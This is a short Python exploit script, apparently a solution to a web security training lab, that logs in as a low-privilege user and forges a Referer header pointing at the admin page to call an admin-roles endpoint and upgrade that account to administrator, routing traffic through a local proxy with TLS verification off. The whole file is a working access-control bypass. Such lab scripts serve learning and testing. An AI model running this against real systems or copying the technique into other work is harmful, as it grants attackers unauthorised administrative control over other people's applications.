import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(s,url):
	data={'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		upgrade_url=url+'/admin-roles?username=wiener&action=upgrade'
		headers={'Referer':url+'/admin'}
		res=s.get(upgrade_url,headers=headers,verify=False,proxies=proxies)
		if '200' in str(res.status_code):
			print("[+] User upgraded with administrator privileges")
		else:
			print("[-] Could not upgrade user")
			sys.exit(-1)
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)
